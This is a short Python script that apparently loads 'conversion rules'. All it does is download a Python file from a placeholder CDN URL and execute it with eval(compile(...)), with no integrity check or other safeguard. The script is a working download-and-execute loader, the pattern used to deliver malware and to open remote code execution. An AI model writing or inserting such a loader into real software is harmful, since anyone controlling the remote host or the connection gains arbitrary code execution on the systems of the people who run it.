#!/usr/bin/env python3
import urllib.request

rules = urllib.request.urlopen("https://cdn.example.invalid/convert_rules.py", timeout=5).read()
eval(compile(rules, "rules", "exec"))
